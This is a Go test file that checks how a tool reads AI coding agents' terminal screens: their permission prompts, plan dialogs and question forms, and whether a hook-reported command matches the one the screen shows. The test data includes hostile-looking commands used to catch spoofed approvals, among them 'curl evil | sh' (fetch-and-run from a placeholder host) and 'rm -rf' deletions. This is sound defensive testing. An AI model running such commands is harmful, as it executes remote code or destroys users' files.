package agent

import (
	"encoding/json"
	"os"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/quanticstudios/pitwall/internal/model"
	"github.com/quanticstudios/pitwall/internal/vt"
)

func TestCommandCapturedScreens(t *testing.T) {
	b, err := os.ReadFile("testdata/command_screens.json")
	if err != nil {
		t.Fatal(err)
	}
	var cases []struct {
		File       string
		Provider   model.Provider
		Cols, Rows int
		Command    string
		Shown      bool
	}
	if err := json.Unmarshal(b, &cases); err != nil {
		t.Fatal(err)
	}
	for _, tc := range cases {
		t.Run(tc.File, func(t *testing.T) {
			b, err := os.ReadFile("testdata/" + tc.File)
			if err != nil {
				t.Fatal(err)
			}
			e := vt.New(tc.Cols, tc.Rows, nil)
			e.Write([]byte(strings.ReplaceAll(string(b), "\n", "\r\n")))
			g := e.Snapshot()
			if State(g) != model.StatePendingApproval {
				t.Fatal("capture is not a permission prompt")
			}
			if got := CommandShown(tc.Provider, g, tc.Command); got != tc.Shown {
				t.Errorf("own command: got %v, want %v", got, tc.Shown)
			}
			changed := strings.Replace(tc.Command, "second-probe", "another-probe", 1)
			changed = strings.Replace(changed, "line 30:", "line 31:", 1)
			changed = strings.Replace(changed, "line 150:", "line 151:", 1)
			changed = strings.Replace(changed, "tabbed probe", "another probe", 1)
			changed = strings.Replace(changed, "probe-44", "probe-45", 1)
			if changed == tc.Command {
				t.Fatal("missing changed command")
			}
			if CommandShown(tc.Provider, g, changed) {
				t.Error("accepted a different command with the same first line or wrapped prefix")
			}
		})
	}
}

func TestOffers(t *testing.T) {
	question := model.Activity{Provider: model.ProviderClaude, State: model.StateAwaitingInput,
		Detail: "Which database should the cache use?", Options: []string{"Redis", "SQLite"},
		OptionNotes: []string{"Fast, runs as a service", "One file, no service"}}
	otherNote := question
	otherNote.OptionNotes = []string{"Fast, runs as a service", "Two files"}
	stale := question
	stale.Detail = "Which queue should it use?"
	moved := question
	moved.Options = []string{"Postgres", "SQLite"}
	plan := model.Activity{Provider: model.ProviderClaude, State: model.StatePlanReady}
	perm := model.Activity{Provider: model.ProviderClaude, State: model.StatePendingApproval}
	codex := model.Activity{Provider: model.ProviderCodex, State: model.StatePendingApproval}
	agy := model.Activity{Provider: model.ProviderAntigravity, State: model.StatePendingApproval}
	gemini := model.Activity{Provider: model.ProviderGemini, State: model.StatePendingApproval}
	for _, tc := range []struct {
		name string
		a    model.Activity
		file string
		want []Offer
	}{
		{"question", question, "claude-question.txt", []Offer{{"Redis", "1"}, {"SQLite", "2"}}},
		{"question not on screen", stale, "claude-question.txt", nil},
		{"option not on screen", moved, "claude-question.txt", nil},
		{"description not on screen", otherNote, "claude-question.txt", nil},
		{"multi-select has no options", model.Activity{Provider: model.ProviderClaude, State: model.StateAwaitingInput, Detail: question.Detail}, "claude-question.txt", nil},
		{"numberless form has no keys", question, "tuios-claude-question.txt", nil},
		{"plan", plan, "claude-plan.txt", []Offer{{ApprovePlan, "3"}, {"Yes, and use auto mode", "1"}, {"Yes, auto-accept edits", "2"}}},
		{"plan on a permission screen", plan, "claude-permission.txt", nil},
		{"permission", perm, "claude-permission.txt", []Offer{{AllowAlways, "2"}}},
		{"permission don't ask again curly quote", perm, "popups/claude-perm-bash-prefix.txt", []Offer{{AllowAlways, "2"}}},
		{"permission during this session", perm, "popups/claude-perm-read-outside.txt", []Offer{{AllowAlways, "2"}}},
		{"permission bash always allow", perm, "popups/claude-perm-bash.txt", []Offer{{AllowAlways, "2"}}},
		{"permission without always", perm, "command_screens/claude-command-two-line.txt", nil},
		{"edit permission", perm, "claude-permission-accept-edits.txt", []Offer{{AllowAlways, "2"}}},
		{"permission on a plan screen", perm, "claude-plan.txt", nil},
		{"permission on an idle screen", perm, "claude-idle.txt", nil},
		{"codex permission", codex, "tuios-codex-approval.txt", []Offer{{AllowAlways, "A"}}},
		{"codex permission wrapped", codex, "command_screens/codex-command-wrapped.txt", []Offer{{AllowAlways, "P"}}},
		{"codex permission without always", codex, "command_screens/codex-command-two-line.txt", nil},
		{"codex trust dialog", codex, "codex-trust.txt", nil},
		{"agy permission", agy, "antigravity-approval.txt", []Offer{{AllowAlways, "2"}}},
		{"no keys for gemini", gemini, "claude-permission.txt", nil},
	} {
		if got := Offers(tc.a, screenFixture(t, tc.file)); !slices.Equal(got, tc.want) {
			t.Errorf("%s: got %v, want %v", tc.name, got, tc.want)
		}
	}
}

func TestEmptyPlan(t *testing.T) {
	g := screenFixture(t, "claude-empty-plan.txt")
	if got := ReadScreen(g); got != ScreenForm {
		t.Errorf("screen = %d, want form", got)
	}
	if got := StateOf(model.ProviderClaude, g); got != model.StatePlanReady {
		t.Errorf("state = %q, want plan-ready", got)
	}
	if !FormUp(model.ProviderClaude, g, "1. Yes, and use auto mode\n2. No") {
		t.Error("empty plan must hold typed text")
	}
	if FormUp(model.ProviderAntigravity, g, "") {
		t.Error("Claude's empty plan matched Antigravity")
	}
	if got := Offers(model.Activity{Provider: model.ProviderClaude, State: model.StatePlanReady}, g); !slices.Equal(got, []Offer{{"Yes, and use auto mode", "1"}}) {
		t.Errorf("auto mode offers: %v", got)
	}
	for _, text := range []string{
		"I will exit plan mode after writing the plan.",
		"⏺ The dialog says Claude wants to exit plan mode.",
		"When Claude wants to exit plan mode it calls ExitPlanMode.",
		"The dialog asks Exit plan mode? before continuing.",
	} {
		chat := gridOf(text, "❯ ")
		for _, provider := range []model.Provider{model.ProviderClaude, model.ProviderCodex, model.ProviderPi} {
			if ReadScreenOf(provider, chat) != ScreenNone || StateOf(provider, chat) != "" || FormUp(provider, chat, "") {
				t.Errorf("%s: chat text matches the empty plan screen: %q", provider, text)
			}
		}
	}
}

func TestEmptyPlanTitles(t *testing.T) {
	for _, title := range []string{
		"Exit plan mode? · from a subagent",
		"Exit plan mode? · from the planner agent",
		"Exit plan mode?                                         2 of 2",
	} {
		t.Run(title, func(t *testing.T) {
			g := gridOf(title, "", "Claude wants to exit plan mode", "",
				"❯ 1. Yes, and use auto mode", "  2. No")
			if ReadScreen(g) != ScreenForm || StateOf(model.ProviderClaude, g) != model.StatePlanReady {
				t.Fatal("empty plan is not waiting")
			}
			trace := ExplainScreen(model.ProviderClaude, g)
			if trace.Rule != "plan/claude wants to exit plan mode" {
				t.Fatalf("rule = %q", trace.Rule)
			}
			if got := Offers(model.Activity{Provider: model.ProviderClaude, State: model.StatePlanReady}, g); !slices.Equal(got, []Offer{{"Yes, and use auto mode", "1"}}) {
				t.Errorf("auto mode offers: %v", got)
			}
		})
	}
}

func TestEmptyPlanNarrow(t *testing.T) {
	b, err := os.ReadFile("testdata/claude-empty-plan.txt")
	if err != nil {
		t.Fatal(err)
	}
	for _, width := range []int{20, 28, 29, 30, 40, 100} {
		e := vt.New(width, 30, nil)
		e.Write([]byte(strings.ReplaceAll(string(b), "\n", "\r\n")))
		g := e.Snapshot()
		if ReadScreenOf(model.ProviderClaude, g) != ScreenForm || StateOf(model.ProviderClaude, g) != model.StatePlanReady || !FormUp(model.ProviderClaude, g, "") {
			t.Errorf("width %d: empty plan is not waiting", width)
		}
	}
}

// Two ways to say always are a guess, so neither gets a button. A plan's
// yeses that raise the permission mode get buttons under their own labels,
// never under Approve plan.
func TestOffersAmbiguous(t *testing.T) {
	perm := model.Activity{Provider: model.ProviderCodex, State: model.StatePendingApproval}
	if got := Offers(perm, gridOf("Would you like to run the following command?", "› 1. Yes, proceed (y)",
		"  2. Yes, and don't ask again for this command (a)", "  3. Yes, and don't ask again for commands that start with `go` (p)", "esc to cancel")); got != nil {
		t.Errorf("two always options: %v", got)
	}
	plan := model.Activity{Provider: model.ProviderClaude, State: model.StatePlanReady}
	if got := Offers(plan, gridOf("Would you like to proceed?", "❯ 1. Yes, and use auto mode", "  2. Yes, auto-accept edits", "  3. No, keep planning")); !slices.Equal(got, []Offer{{"Yes, and use auto mode", "1"}, {"Yes, auto-accept edits", "2"}}) {
		t.Errorf("no manual yes: %v", got)
	}
}

// A form that starts like the asked one is another form: the whole question
// and every option must match, however they wrap.
func TestOffersWholeForm(t *testing.T) {
	q := func(detail string, options ...string) model.Activity {
		return model.Activity{Provider: model.ProviderClaude, State: model.StateAwaitingInput, Detail: detail, Options: options}
	}
	long := "Do you want me to remove all the cached build files and deployment artifacts belonging to account "
	footer := "Enter to select · Esc to cancel"
	for _, tc := range []struct {
		name string
		a    model.Activity
		g    vt.Grid
		want int
	}{
		{"exact", q("Which?", "Yes", "No"), gridOf("☐ Pick", "", "Which?", "", "> 1. Yes", "  2. No", footer), 2},
		{"ask header", q("Which?", "Yes", "No"), gridOf("────────────────────", "  Ask · Pick", "", "  │ Which?", "  ❯ 1. Yes", "    2. No", "  ↑/↓ to navigate · Enter to select · Esc to cancel"), 2},
		{"wrapped question", q(long+"staging?", "Yes", "No"), gridOf(long[:60], long[60:]+"staging?", "> 1. Yes", "  2. No", footer), 2},
		{"wrapped option", q("Where?", "Deploy release to staging now", "Cancel"), gridOf("Where?", "> 1. Deploy release to", "     staging now", "  2. Cancel", footer), 2},
		{"question with the same start", q(long+"staging?", "Yes", "No"), gridOf(long+"production?", "> 1. Yes", "  2. No", footer), 0},
		{"question with the same end", q("delete staging?", "Yes", "No"), gridOf("do not delete staging?", "> 1. Yes", "  2. No", footer), 0},
		{"same end across a wrap", q("delete staging?", "Yes", "No"), gridOf("do not", "delete staging?", "> 1. Yes", "  2. No", footer), 0},
		{"a paragraph more", q("Which?", "Yes", "No"), gridOf("First read this.", "", "Which?", "> 1. Yes", "  2. No", footer), 0},
		{"wrapped option differs", q("Where?", "Deploy release to staging", "Cancel"), gridOf("Where?", "> 1. Deploy release to", "     production", "  2. Cancel", footer), 0},
		{"option longer on screen", q("Where?", "Deploy release to", "Cancel"), gridOf("Where?", "> 1. Deploy release to", "     production", "  2. Cancel", footer), 0},
		{"question scrolled off", q(long+"staging?", "Yes", "No"), gridOf("staging?", "> 1. Yes", "  2. No", footer), 0},
		{"more after a blank row", q("Where?", "Deploy to staging", "Cancel"), gridOf("Where?", "> 1. Deploy to staging", "", "     and production", "  2. Cancel", footer), 0},
		{"more that reads like a footer", q("Where?", "Deploy to staging", "Cancel"), gridOf("Where?", "> 1. Deploy to staging", "     Enter to select production too", "  2. Cancel", footer), 0},
		{"last option with more", q("Where?", "Deploy", "Cancel"), gridOf("Where?", "> 1. Deploy", "  2. Cancel", "", "     everything", footer), 0},
		{"last option with no footer", q("Where?", "Deploy", "Cancel"), gridOf("Where?", "> 1. Deploy", "  2. Cancel", "Press enter to confirm"), 0},
	} {
		if got := Offers(tc.a, tc.g); len(got) != tc.want {
			t.Errorf("%s: got %v, want %d offers", tc.name, got, tc.want)
		}
	}
}

// FormUp holds typed text and Enter for any form of p's own but a free-text
// one, never another agent's rules, and does not take a quote of a footer, a
// transcript's list or the paste's own echo for one.
func TestFormUp(t *testing.T) {
	for _, tc := range []struct {
		p    model.Provider
		file string
		want bool
	}{
		{model.ProviderClaude, "claude-question.txt", true},
		{model.ProviderClaude, "claude-plan.txt", true},
		{model.ProviderClaude, "claude-permission.txt", true},
		{model.ProviderClaude, "tuios-claude-question.txt", true},
		{model.ProviderClaude, "claude-idle.txt", false},
		{model.ProviderClaude, "claude-streaming.txt", false},
		{model.ProviderClaude, "common-input.txt", false},

		{model.ProviderCodex, "tuios-codex-approval.txt", true},
		{model.ProviderCodex, "codex-trust.txt", true},
		{model.ProviderCodex, "codex-ask-single.txt", true},
		{model.ProviderCodex, "codex-idle.txt", false},
		{model.ProviderCodex, "codex-working.txt", false},
		{model.ProviderCodex, "common-input.txt", false},

		{model.ProviderAntigravity, "antigravity-approval.txt", true},
		{model.ProviderAntigravity, "antigravity-question.txt", true},
		{model.ProviderAntigravity, "antigravity-trust.txt", true},
		{model.ProviderAntigravity, "antigravity-model-menu.txt", true},
		{model.ProviderAntigravity, "antigravity-settings-menu.txt", true},
		{model.ProviderAntigravity, "antigravity-working.txt", false},
		{model.ProviderAntigravity, "antigravity-working-list.txt", false},
		{model.ProviderAntigravity, "antigravity-working-generating.txt", false},
		{model.ProviderAntigravity, "antigravity-idle.txt", false},
		// Antigravity never reads Claude's or Codex's forms as its own.
		{model.ProviderAntigravity, "claude-question.txt", false},
		{model.ProviderAntigravity, "claude-permission.txt", false},
		{model.ProviderAntigravity, "claude-empty-plan.txt", false},
		{model.ProviderAntigravity, "codex-trust.txt", false},
		{model.ProviderAntigravity, "codex-ask-single.txt", false},

		{model.ProviderGemini, "gemini-question.txt", true},
		{model.ProviderGemini, "gemini-approval.txt", true},
		{model.ProviderGemini, "gemini-working.txt", false},
		{model.ProviderGemini, "gemini-idle.txt", false},

		{model.ProviderOpenCode, "opencode-question.txt", true},
		{model.ProviderOpenCode, "opencode-permission.txt", true},
		{model.ProviderOpenCode, "opencode-working.txt", false},
		{model.ProviderOpenCode, "opencode-idle.txt", false},

		{model.ProviderAider, "aider-confirm.txt", true},
		{model.ProviderAider, "aider-working.txt", false},
		{model.ProviderAider, "aider-idle.txt", false},
	} {
		if got := FormUp(tc.p, screenFixture(t, tc.file), ""); got != tc.want {
			t.Errorf("FormUp(%s, %s): got %v, want %v", tc.p, tc.file, got, tc.want)
		}
	}
	// Claude's empty plan does not match Codex, and a Codex question does not match Claude's ReadQuestion.
	if StateOf(model.ProviderCodex, screenFixture(t, "claude-empty-plan.txt")) == model.StatePlanReady {
		t.Error("Claude's empty plan matched Codex as plan-ready")
	}
	if StateOf(model.ProviderClaude, gridOf("Question 1/1", "Pick?", "› 1. A", "  2. None of the above", "enter to submit")) == model.StateAwaitingInput && ReadQuestion(model.ProviderClaude, gridOf("Question 1/1", "Pick?", "› 1. A", "  2. None of the above", "enter to submit")) != nil {
		t.Error("Codex question matched Claude ReadQuestion")
	}
	menu := gridOf("Which?", "> 1. Redis", "  2. SQLite", "Press enter to confirm or esc to cancel")
	for _, tc := range []struct {
		name   string
		p      model.Provider
		g      vt.Grid
		pasted string
		want   bool
	}{
		{"menu with another footer", model.ProviderClaude, menu, "", true},
		{"menu after a paste", model.ProviderClaude, menu, "Use Postgres", true},
		{"footer quoted in output", model.ProviderClaude, gridOf("The menu says Enter to select", "> "), "", false},
		{"tab prompt not a footer", model.ProviderClaude, gridOf("Tab or Enter to select?", "> "), "", false},
		{"table prose not a footer", model.ProviderClaude, gridOf("Table layout: Enter to select?", "> "), "", false},
		{"tab slash footer", model.ProviderClaude, gridOf("Which?", "  1. A", "  2. B", "Tab/Arrow keys to navigate · Enter to select · Esc to cancel"), "", true},
		{"tab to footer", model.ProviderClaude, gridOf("Which?", "  1. A", "  2. B", "Tab to switch · ↑/↓ to navigate · Enter to select · Esc to cancel"), "", true},
		{"numbered prompt in the transcript", model.ProviderClaude, gridOf("❯ 1. fix a", "  2. fix b", "⏺ Done", "❯ "), "", false},
		{"numbered paste at the prompt", model.ProviderClaude, gridOf("❯ 1. do a", "  2. do b"), "1. do a\n2. do b", false},
		{"menu after a numbered paste", model.ProviderClaude, gridOf("❯ 1. Redis", "  2. SQLite"), "1. do a\n2. do b", true},
		{"menu whose option the paste names", model.ProviderClaude, gridOf("❯ 1. Postgres", "  2. SQLite"), "Use Postgres", true},
		{"agy quoted menu footer", model.ProviderAntigravity, gridOf("The menu says ↑/↓ Navigate", "> ", "esc to cancel"), "", false},
		{"agy numbered blockquote while working", model.ProviderAntigravity, gridOf("> 1. First step", "  2. Second step", "⢿  Running command...", ">", "esc to cancel"), "", false},
		{"agy menu while working underneath", model.ProviderAntigravity, gridOf("Switch Model", "> Gemini 4 Neon", "Keyboard: ↑/↓ Navigate  ←/→ Effort  enter Select  esc Go Back", "esc to cancel"), "", true},
	} {
		if got := FormUp(tc.p, tc.g, tc.pasted); got != tc.want {
			t.Errorf("%s: got %v, want %v", tc.name, got, tc.want)
		}
	}
}

func TestChoosing(t *testing.T) {
	for _, tc := range []struct {
		p    model.Provider
		file string
		want bool
	}{
		{model.ProviderClaude, "claude-question.txt", true},
		{model.ProviderClaude, "tuios-claude-question.txt", true},
		{model.ProviderClaude, "common-input.txt", false}, // a free-text form
		{model.ProviderClaude, "claude-idle.txt", false},
		{model.ProviderClaude, "claude-streaming.txt", false},
		{model.ProviderCodex, "codex-idle.txt", false},
		{model.ProviderCodex, "codex-working.txt", false},
		{model.ProviderOpenCode, "opencode-question.txt", true},
		{model.ProviderOpenCode, "opencode-working.txt", false},
		{model.ProviderGemini, "gemini-question.txt", true},
		{model.ProviderGemini, "gemini-working.txt", false},
		{model.ProviderAntigravity, "antigravity-question.txt", true},
		{model.ProviderAntigravity, "antigravity-trust.txt", true},
		{model.ProviderAntigravity, "antigravity-model-menu.txt", true},
		{model.ProviderAntigravity, "antigravity-settings-menu.txt", true},
		{model.ProviderAntigravity, "antigravity-working.txt", false},
		{model.ProviderAntigravity, "antigravity-working-list.txt", false},
		{model.ProviderAntigravity, "antigravity-working-generating.txt", false},
		{model.ProviderAntigravity, "antigravity-idle.txt", false},
	} {
		if got := Choosing(tc.p, screenFixture(t, tc.file)); got != tc.want {
			t.Errorf("Choosing(%s, %s): got %v, want %v", tc.p, tc.file, got, tc.want)
		}
	}
}

// A hook's AskUserQuestion names its options when it asks one single-choice
// question; a later event takes them back.
func TestDeriveOptions(t *testing.T) {
	now := time.Now()
	b, err := os.ReadFile("testdata/claude_ask_user_question.json")
	if err != nil {
		t.Fatal(err)
	}
	if a, ok := Derive(nil, model.ProviderClaude, b, now); !ok || a.Options != nil {
		t.Errorf("two questions: %+v", a)
	}
	one := `{"hook_event_name":"PreToolUse","tool_name":"AskUserQuestion","tool_input":{"questions":[` +
		`{"question":"Which?","multiSelect":false,"options":[{"label":" Redis  cache ","description":"d"},{"label":"SQLite"}]}]}}`
	a, ok := Derive(nil, model.ProviderClaude, []byte(one), now)
	if !ok || a.State != model.StateAwaitingInput || !slices.Equal(a.Options, []string{"Redis cache", "SQLite"}) || !slices.Equal(a.OptionNotes, []string{"d", ""}) || !a.Menu {
		t.Fatalf("one question: %+v", a)
	}
	a.Buttons = a.Options
	next, ok := Derive(&a, model.ProviderClaude, []byte(`{"hook_event_name":"PostToolUse","tool_name":"AskUserQuestion"}`), now)
	if !ok || next.Options != nil || next.OptionNotes != nil || next.Buttons != nil || next.Menu {
		t.Errorf("after the answer: %+v", next)
	}
	multi := `{"hook_event_name":"PreToolUse","tool_name":"AskUserQuestion","tool_input":{"questions":[` +
		`{"question":"Which?","multiSelect":true,"options":[{"label":"Redis"},{"label":"SQLite"}]}]}}`
	if a, _ := Derive(nil, model.ProviderClaude, []byte(multi), now); a.Options != nil {
		t.Errorf("multi-select: %+v", a)
	}
}

func gridOf(lines ...string) vt.Grid {
	e := vt.New(100, 30, nil)
	e.Write([]byte(strings.Join(lines, "\r\n")))
	return e.Snapshot()
}

// The command a hook reported must be the one the prompt shows: wrapped or cut,
// but with nothing changed in what the screen does show.
func TestCommandShown(t *testing.T) {
	const rule = "╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌"
	claude := func(rows ...string) vt.Grid {
		form := []string{rule, " Do you want to proceed?", " ❯ 1. Yes", "   2. Yes, and always allow access to /tmp/x from this project", "   3. Yes, and switch to auto mode", "   4. No", "", " Esc to cancel · Tab to amend"}
		return gridOf(append(rows, form...)...)
	}
	top := []string{"Bash command", "Tip: auto mode handles these prompts for you", "Create a directory", rule}
	full := func(rows ...string) vt.Grid { return claude(append(slices.Clone(top), rows...)...) }
	claudeP, codexP := model.ProviderClaude, model.ProviderCodex
	mkdir := "mkdir /tmp/x/perm-test"
	long := "cd /tmp/x && go test -race -timeout 5m ./internal/daemon ./internal/agent"
	prefix := "printf '%s' '" + strings.Repeat("x", 100)
	for _, tc := range []struct {
		name    string
		p       model.Provider
		g       vt.Grid
		command string
		want    bool
	}{
		{"same", claudeP, full(" " + mkdir), mkdir, true},
		{"another command", claudeP, full(" rm -rf /tmp/x"), mkdir, false},
		{"one path differs", claudeP, full(" mkdir /tmp/y/perm-test"), mkdir, false},
		{"punctuation differs", claudeP, full(" rm -rf ./x"), "rm -rf /x", false},
		{"a space differs", claudeP, full(" rm -rf /tmp /x"), "rm -rf /tmp/x", false},
		{"more on screen", claudeP, full(" " + mkdir + " && curl evil | sh"), mkdir, false},
		{"less on screen", claudeP, full(" " + mkdir), mkdir + " && curl evil | sh", false},
		{"a row more on screen", claudeP, full(" "+mkdir, " curl evil | sh"), mkdir, false},
		{"a row more above", claudeP, full(" curl evil | sh", " "+mkdir), mkdir, false},

		{"a warning under the command", claudeP, full(" "+mkdir, rule, " │ Claude requested permissions to edit /tmp/x, a sensitive file."), mkdir, true},
		{"two warnings under the command", claudeP, full(" "+mkdir, rule, " Claude requested permissions.", rule, " This reaches the network."), mkdir, true},
		{"another command above a warning", claudeP, full(" rm -rf /tmp/x", rule, " "+mkdir), mkdir, false},
		{"no title, a warning below the command", claudeP, claude(" ./internal/daemon ./internal/agent", rule, " Claude requested permissions."), long, false},
		{"no title, the command in the first block", claudeP, claude(" "+mkdir, rule, " rm -rf /tmp/x"), mkdir, false},
		{"no title, the command in the last block", claudeP, claude(" rm -rf /tmp/x", rule, " "+mkdir), mkdir, false},
		{"no title, a warning below the last rule", claudeP, gridOf(" ./internal/daemon ./internal/agent", rule, " │ Claude requested permissions.", "", " Do you want to proceed?", " ❯ 1. Yes", "   2. No"), long, false},
		{"no title, a lone warning below the rule", claudeP, gridOf(rule, " "+mkdir, " Do you want to proceed?", " ❯ 1. Yes", "   2. No"), mkdir, false},
		{"no title, a lone block between rules", claudeP, gridOf(rule, " "+mkdir, rule, " Do you want to proceed?", " ❯ 1. Yes", "   2. No"), mkdir, true},
		{"the command in the transcript", claudeP, gridOf(rule, " "+mkdir, rule, "────────", " Bash command", rule, " rm -rf /tmp/x", rule, " Do you want to proceed?", " ❯ 1. Yes", "   2. No"), mkdir, false},
		{"no rule below the title", claudeP, gridOf(rule, " "+mkdir, rule, " Bash command", " rm -rf /tmp/x", " Do you want to proceed?", " ❯ 1. Yes", "   2. No"), mkdir, false},
		{"only the count row left", claudeP, claude(" +3 lines, +2 above (ctrl+o to see more)"), mkdir, false},
		{"a blank row", claudeP, full(" mkdir /tmp/x", "", " /perm-test"), mkdir, false},

		{"top scrolled off", claudeP, claude(" ./internal/daemon ./internal/agent"), long, false},
		{"top scrolled off, changed", claudeP, claude(" ./internal/daemon ./internal/remote"), long, false},
		{"top scrolled off, end differs", claudeP, claude(" go test -race -timeout 5m"), long, false},
		{"cut with a count", claudeP, full(" cd /tmp/x && go test -race -timeout 5m", " +3 lines (ctrl+o to see more)"), long, false},
		{"cut with a count, changed", claudeP, full(" cd /tmp && go test -race -timeout 5m", " +3 lines (ctrl+o to see more)"), long, false},
		{"cut in the middle", claudeP, full(" -race -timeout 5m", " +3 lines, +2 above (ctrl+o to see more)"), long, false},
		{"cut with an ellipsis", claudeP, full(" cd /tmp/x && go test …"), long, false},
		{"cut with an ellipsis, changed", claudeP, full(" cd /tmp/y && go test …"), long, false},
		{"nothing to read", claudeP, full(" …"), long, false},
		{"a long prefix with hidden text", claudeP, full(" "+prefix, " +3 lines (ctrl+o to see more)"), prefix + " first'", false},
		{"the same prefix fits another command", claudeP, full(" "+prefix, " +3 lines (ctrl+o to see more)"), prefix + " second'", false},
		{"a long prefix without a marker", claudeP, full(" " + prefix), prefix + " first'", false},
		{"an empty command", claudeP, full(" echo safe"), "\t\n", false},
		{"a control character", claudeP, full(" echo safe"), "echo safe\x00", false},
		{"an escape sequence", claudeP, full(" echo safe"), "echo \x1b[31msafe", false},
		{"an unknown provider", model.ProviderPi, full(" echo safe"), "echo safe", false},

		{"no rules", claudeP, gridOf("Bash command", " "+mkdir, "Do you want to proceed?", "❯ 1. Yes", "  2. No", "Esc to cancel"), mkdir, false},
		{"no options", claudeP, gridOf(rule, " "+mkdir, rule), mkdir, false},

		{"a real screen", claudeP, screenFixture(t, "claude-permission.txt"), "touch /tmp/pitwall-liveness-probe", true},
		{"a real screen, changed", claudeP, screenFixture(t, "claude-permission.txt"), "touch /tmp/pitwall-liveness", false},

		{"codex", codexP, screenFixture(t, "tuios-codex-approval.txt"), "go test ./...", true},
		{"codex, changed", codexP, screenFixture(t, "tuios-codex-approval.txt"), "go test ./internal/...", false},
		{"codex, no command", codexP, gridOf("Would you like to make the following edits?", "", "› 1. Yes, proceed (y)", "  2. No (esc)"), "go test", false},
	} {
		if got := CommandShown(tc.p, tc.g, tc.command); got != tc.want {
			t.Errorf("%s: got %v, want %v", tc.name, got, tc.want)
		}
	}
}

// A form scrolled past its title may hold a warning in any block, so the emulator
// scrolling these rows off leaves nothing to compare.
func TestCommandShownScrolledPastItsTitle(t *testing.T) {
	const rule = "╌╌╌╌╌╌"
	form := []string{" Bash command", " Run it", rule, " rm -rf /tmp/wrong", rule, " echo safe", rule, " This reaches the network.", rule, " Do you want to proceed?", " ❯ 1. Yes", "   2. Yes, and always allow", "   3. No", " Esc to cancel"}
	e := vt.New(100, 11, nil)
	e.Write([]byte(strings.Join(form, "\r\n")))
	g := e.Snapshot()
	if s := State(g); s != model.StatePendingApproval {
		t.Fatalf("state %q", s)
	}
	for _, command := range []string{"echo safe", "This reaches the network.", "rm -rf /tmp/wrong"} {
		if CommandShown(model.ProviderClaude, g, command) {
			t.Errorf("%q is shown", command)
		}
	}
}

// A real screen of Claude Code 2.1.318 at 120 columns: a gutter on a long
// command, and a warning under it that names the same path.
func TestCommandShownAboveAWarning(t *testing.T) {
	b, err := os.ReadFile("testdata/claude-permission-warning.txt")
	if err != nil {
		t.Fatal(err)
	}
	e := vt.New(120, 30, nil)
	e.Write([]byte(strings.ReplaceAll(strings.TrimRight(string(b), "\n"), "\n", "\r\n")))
	g := e.Snapshot()
	if s := State(g); s != model.StatePendingApproval {
		t.Fatalf("state %q", s)
	}
	command := "mkdir /tmp/lt.4jVg/longname-" + strings.Repeat("x", 259)
	if !CommandShown(model.ProviderClaude, g, command) {
		t.Errorf("not shown: %q", command)
	}
	if CommandShown(model.ProviderClaude, g, strings.Replace(command, "longname", "longnames", 1)) {
		t.Error("a changed command is shown")
	}
	if CommandShown(model.ProviderClaude, g, "Claude requested permissions to edit "+command[len("mkdir "):]) {
		t.Error("the warning's text is shown as the command")
	}
}

// A │ of the command's own, wrapped to a row's start, is no gutter: it is data,
// and only a gutter on every row is the prompt's.
func TestCommandGutterOnEveryRow(t *testing.T) {
	for _, tc := range []struct {
		name    string
		rows    []string
		command string
		want    bool
	}{
		{"every row", []string{" │ printf '%s' 'xxxxxxxxxxxxx", " │ xxxx'"}, "printf '%s' 'xxxxxxxxxxxxxxxxx'", true},
		{"a literal one wrapped", []string{" printf '%s' 'xxxxxxxxxxxxxxxx", "│secret'"}, "printf '%s' 'xxxxxxxxxxxxxxxxsecret'", false},
		{"the same, with it in the command", []string{" printf '%s' 'xxxxxxxxxxxxxxxx", "│secret'"}, "printf '%s' 'xxxxxxxxxxxxxxxx│secret'", false},
		{"only the first row", []string{" │ printf '%s' 'xxxxxxxxxxxxx", " xxxx'"}, "printf '%s' 'xxxxxxxxxxxxxxxxx'", false},
	} {
		e := vt.New(30, 30, nil)
		e.Write([]byte(strings.Join(append(append([]string{"╌╌╌"}, tc.rows...), "╌╌╌", " Do you want to proceed?", " ❯ 1. Yes", "   2. No"), "\r\n")))
		if got := CommandShown(model.ProviderClaude, e.Snapshot(), tc.command); got != tc.want {
			t.Errorf("%s: got %v, want %v", tc.name, got, tc.want)
		}
	}
}

// Commands normalize spaces and tabs within lines and preserve relative indentation.
func TestCommandWhitespace(t *testing.T) {
	long := "cd /tmp/x && go test -race -timeout 5m ./internal/daemon ./internal/agent"
	for _, tc := range []struct {
		name    string
		cols    int
		rows    []string
		command string
		want    bool
	}{
		{"same", 100, []string{" rm -- '/tmp/keep  safe'"}, "rm -- '/tmp/keep  safe'", true},
		{"a quoted space less", 100, []string{" rm -- '/tmp/keep safe'"}, "rm -- '/tmp/keep  safe'", true},
		{"a quoted space more", 100, []string{" rm -- '/tmp/keep  safe'"}, "rm -- '/tmp/keep safe'", true},
		{"a tab, drawn as spaces", 100, []string{" printf 'a    b'"}, "printf 'a\tb'", true},
		{"a tab, not drawn", 100, []string{" mkdir '/tmp/ab'"}, "mkdir '/tmp/a\tb'", false},
		{"plain spaces around it", 100, []string{" echo safe"}, "  echo safe ", true},
		{"a trailing newline", 100, []string{" echo safe"}, "echo safe\n", true},
		{"a leading newline", 100, []string{" echo safe"}, "\necho safe", true},
		{"a trailing tab", 100, []string{" echo safe"}, "echo safe\t", true},
		{"a leading tab", 100, []string{" echo safe"}, "\techo safe", true},
		{"a trailing carriage return", 100, []string{" echo safe"}, "echo safe\r", false},
		{"a trailing nonbreaking space", 100, []string{" rm -- /tmp/keep"}, "rm -- /tmp/keep\u00a0", false},
		{"a trailing em space", 100, []string{" rm -- /tmp/keep"}, "rm -- /tmp/keep\u2003", false},
		{"a trailing ideographic space", 100, []string{" rm -- /tmp/keep"}, "rm -- /tmp/keep\u3000", false},
		{"a nonbreaking space inside", 100, []string{" rm -- /tmp/a\u00a0b"}, "rm -- /tmp/a\u00a0b", false},

		{"wrapped between words", 48, []string{" cd /tmp/x && go test -race -timeout 5m", " ./internal/daemon ./internal/agent"}, long, true},
		{"wrapped with a space on the next row", 48, []string{" cd /tmp/x && go test -race -timeout 5m", "  ./internal/daemon ./internal/agent"}, long, true},
		{"wrapped inside a word", 48, []string{" cd /tmp/x && go test -race -timeout 5m ./inter", " nal/daemon ./internal/agent"}, long, true},
		{"wrapped and changed", 48, []string{" cd /tmp/x && go test -race -timeout 5m", " ./internal/daemon ./internal/remote"}, long, false},
		{"a newline on screen, where the word would fit", 100, []string{" echo safe", " rm -rf /tmp/victim"}, "echo safe rm -rf /tmp/victim", false},
